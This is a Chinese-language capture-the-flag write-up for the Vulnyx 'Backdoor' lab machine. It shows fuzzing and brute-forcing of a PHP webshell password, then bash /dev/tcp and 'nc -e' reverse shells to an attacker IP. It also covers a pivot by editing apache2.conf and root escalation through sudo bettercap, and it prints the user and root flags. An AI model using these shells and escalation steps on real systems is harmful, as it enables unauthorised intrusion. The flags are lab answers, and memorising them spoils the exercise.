---
date: 2024-11-05T22:38:20+08:00
title : 'Vulnyx-Backdoor'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ gobuster dir -u http://192.168.31.251 --wordlist=/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,zip,txt,db,sql
/Backdoor             (Status: 301) [Size: 319] [--> http://192.168.31.251/Backdoor/]

$ wfuzz -c -t 200 --hc=404 --hl=9 -w /usr/share/seclists/Discovery/Web-Content/CommonBackdoors-PHP.fuzz.txt 'http://192.168.31.251/Backdoor/FUZZ'
=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000000267:   200        4 L      5 W        34 Ch       "php-backdoor.php"

$ wfuzz -c --hh=34 -w /usr/share/wordlists/rockyou.txt -d 'password=FUZZ&cmd=id' -u 'http://192.168.31.251/Backdoor/php-backdoor.php'
=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000004807:   200        5 L      8 W        88 Ch       "newpassword"
```

我们平常写webshell都喜欢这么写密码和命令 'password=FUZZ&cmd=id'

```text
$ curl -X POST -d 'password=newpassword&cmd=id' http://192.168.31.251/Backdoor/php-backdoor.php
<pre>
[+] SECURE WEBSHELL
</pre>

uid=33(www-data) gid=33(www-data) groups=33(www-data)

$ curl -X POST -d 'password=newpassword&cmd=bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.31.230%2F1234%200%3E%261%22' http://192.168.31.251/Backdoor/php-backdoor.php

$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.31.230] from (UNKNOWN) [192.168.31.251] 50318
bash: cannot set terminal process group (419): Inappropriate ioctl for device
bash: no job control in this shell
www-data@MiWiFi-RD04-srv:/var/www/html/Backdoor$

www-data@MiWiFi-RD04-srv:/var/www/html/Backdoor$ sudo -l
sudo: unable to resolve host MiWiFi-RD04-srv: Name or service not known
Matching Defaults entries for www-data on MiWiFi-RD04-srv:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User www-data may run the following commands on MiWiFi-RD04-srv:
    (root) NOPASSWD: /usr/sbin/reboot

$ find / -writable 2>/dev/null | grep -v -i -E 'proc|sys|dev|run'
/var/lock
/var/www
/var/www/html
/var/www/html/Backdoor
/var/www/html/Backdoor/php-backdoor.php
/var/www/html/index.html
/var/cache/apache2/mod_cache_disk
/var/lib/php/sessions
/var/tmp
/etc/apache2/apache2.conf
/tmp

www-data@MiWiFi-RD04-srv:/home$ cat /etc/passwd
rootkit:x:1000:1000:rootkit,,,:/home/rootkit:/bin/bash
```

把下面的两行加在apache2.conf后面

```text
www-data@MiWiFi-RD04-srv:/var/www/html/Backdoor$ echo "User rootkit" >> /etc/apache2/apache2.conf
www-data@MiWiFi-RD04-srv:/var/www/html/Backdoor$ echo "Group rootkit" >> /etc/apache2/apache2.conf
```

PS:为啥不用root https://m.zohead.com/archives/linux-apache-root/?wpmp_switcher=true

Linux 发行版中的 apache 因为安全原因默认就不允许以 root 身份运行了，必须修改编译选项BIG_SECURITY_HOLE 重新编译安装 apache 才可以。

这样可以更改 Apache 服务器运行的用户和用户组为 rootkit。

```text
www-data@MiWiFi-RD04-srv:/var/www/html/Backdoor$ sudo reboot
```

再次连接

```text
rootkit@backdoor:/var/www/html/Backdoor$ id
uid=1000(rootkit) gid=1000(rootkit) groups=1000(rootkit)

rootkit@backdoor:~$ cat user.txt
4039028c3f5f91f8332553be6b0b4f24

rootkit@backdoor:/var/www/html/Backdoor$ sudo bettercap
bettercap v2.32.0 (built for linux amd64 with go1.15.15) [type 'help' for a list of commands]
192.168.31.0/24 > 192.168.31.191  » help

           help MODULE : List available commands or show module specific help if no module name is provided.
                active : Show information about active modules.
                  quit : Close the session and exit.
         sleep SECONDS : Sleep for the given amount of seconds.
              get NAME : Get the value of variable NAME, use * alone for all, or NAME* as a wildcard.
        set NAME VALUE : Set the VALUE of variable NAME.
  read VARIABLE PROMPT : Show a PROMPT to ask the user for input that will be saved inside VARIABLE.
                 clear : Clear the screen.
        include CAPLET : Load and run this caplet in the current session.
             ! COMMAND : Execute a shell command and print its output.
        alias MAC NAME : Assign an alias to a given endpoint given its MAC address.

192.168.31.0/24 > 192.168.31.191  » !id
uid=0(root) gid=0(root) groups=0(root)

192.168.31.0/24 > 192.168.31.191  » !nc -e /bin/bash 192.168.31.230 2333

root@backdoor:~# id
uid=0(root) gid=0(root) groups=0(root)
root@backdoor:~# ls
bettercap.history  root.txt
root@backdoor:~# cat root.txt
d9e69ccb84b601fd6ded0d244c6a50d6
```
